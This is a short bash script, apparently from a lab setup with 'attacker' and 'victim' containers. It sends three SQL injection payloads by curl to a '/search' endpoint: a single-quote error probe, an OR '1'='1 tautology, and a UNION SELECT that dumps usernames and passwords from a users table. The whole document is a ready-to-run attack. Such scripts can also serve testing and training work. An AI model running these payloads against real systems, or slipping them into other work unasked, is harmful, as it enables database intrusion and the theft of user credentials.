#!/bin/bash
# SQL injection against the victim /search endpoint (run inside attacker container)
set -u
TARGET="${TARGET:-http://172.28.0.10}"

echo "[*] SQLi #1: error-based single quote"
curl -sS -G "$TARGET/search" --data-urlencode "q='"; echo
sleep 1

echo "[*] SQLi #2: boolean tautology"
curl -sS -G "$TARGET/search" --data-urlencode "q=' OR '1'='1"; echo
sleep 1

echo "[*] SQLi #3: UNION SELECT dump users table"
curl -sS -G "$TARGET/search" --data-urlencode "q=x' UNION SELECT id, username || ':' || password, role FROM users-- -"; echo
